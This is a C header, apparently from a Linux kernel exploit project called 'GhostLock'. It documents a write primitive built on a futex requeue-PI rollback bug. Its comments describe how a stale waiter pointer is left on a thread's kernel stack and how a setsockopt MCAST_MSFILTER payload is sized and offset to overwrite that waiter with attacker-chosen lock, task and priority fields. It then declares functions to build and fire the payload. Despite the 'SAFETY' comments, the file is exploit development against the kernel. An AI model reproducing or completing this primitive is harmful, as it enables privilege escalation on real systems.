/* The GhostLock write primitive: stamp a fake rt_mutex_waiter onto a kernel
 * stack, then make the chain walk dereference it.
 *
 * MENTAL MODEL
 *   1. A thread W blocks in FUTEX_WAIT_REQUEUE_PI(park, target).  Its kernel
 *      stack holds
 *          struct rt_mutex_waiter waiter;        (futex_wait_requeue_pi frame)
 *      and W->pi_blocked_on points at it.
 *   2. Requeueing W onto `target` while a deadlock cycle exists makes
 *      rt_mutex_adjust_prio_chain() return -EDEADLK, and the rollback in
 *      futex_requeue_pi() hits the bug: it clears the *caller's*
 *      pi_blocked_on, not W's.  W keeps a stale pointer to its own stack slot.
 *   3. While W is still parked there, another syscall whose copy_from_user()
 *      reaches that depth rewrites the waiter in place.
 *   4. Re-entering the requeue makes the kernel walk W's chain again, now
 *      reading attacker-chosen waiter->lock / waiter->task / waiter->prio.
 *
 * WHY THE CARRIER IS MCAST_MSFILTER
 *   Measured on this build (scripts/measure-carriers.py):
 *       setsockopt -> do_ip_setsockopt copy_from_user(sp+0x70, optval, 0x108)
 *       payload occupies E-0x170 .. E-0x278
 *       rt_waiter is at E-0x200 and its prio at E-0x250  -> inside
 *   poll() also copies to the stack but only reaches E-0x3c8, i.e. it is
 *   *shallower* than the waiter and can never touch it.  poll is therefore a
 *   calibration carrier only.
 *
 * SAFETY
 *   The stamp always writes a *valid* rt_mutex pointer and a *valid* task
 *   pointer into the fields the walk dereferences, so a mis-stamped waiter
 *   cannot become a wild pointer.  The one genuinely dangerous field,
 *   waiter->lock, is only ever set to a lock this process owns.
 */
#ifndef GL_STAMP_H
#define GL_STAMP_H

#include <stdint.h>

#include "carriers.h"

#define CAR_MCAST_LEN_SAFE 0x200

/* A fully described fake waiter.  Zero means "leave the kernel's value", which
 * keeps the probe safe: an untouched field is one the kernel itself wrote. */
struct fake_waiter {
    uint64_t lock;      /* rt_mutex the walk will trylock  (must be real) */
    uint64_t task;      /* task the walk will boost        (0 = leave alone) */
    uint32_t prio;      /* priority to install             (0 = leave alone) */
    uint32_t deadline;
};

/* Open the carrier socket.  Returns fd or -1. */
int stamp_open(void);

void stamp_close(int fd);

/* Build a 0x108-byte MCAST_MSFILTER payload whose fake-waiter fields land at
 * `prio_off`, `lock_off` and `task_off` inside the payload.
 *
 * `prio_off` is the field the calibration solves for; the others are derived
 * from it using the measured struct layout, so a caller only has to get one
 * number right. */
void stamp_build(uint8_t payload[CAR_MCAST_LEN_SAFE], const struct fake_waiter *w,
                 unsigned prio_off);

/* Fire the carrier: one setsockopt() that copies the payload onto the kernel
 * stack at the depth measured for this build.
 *
 * Returns 0 if the syscall reached the copy (any errno other than EFAULT is
 * fine -- the copy happens before the group-address validation that makes it
 * fail on a machine with no multicast route). */
int stamp_fire(int fd, const uint8_t payload[CAR_MCAST_LEN_SAFE]);

#endif /* GL_STAMP_H */
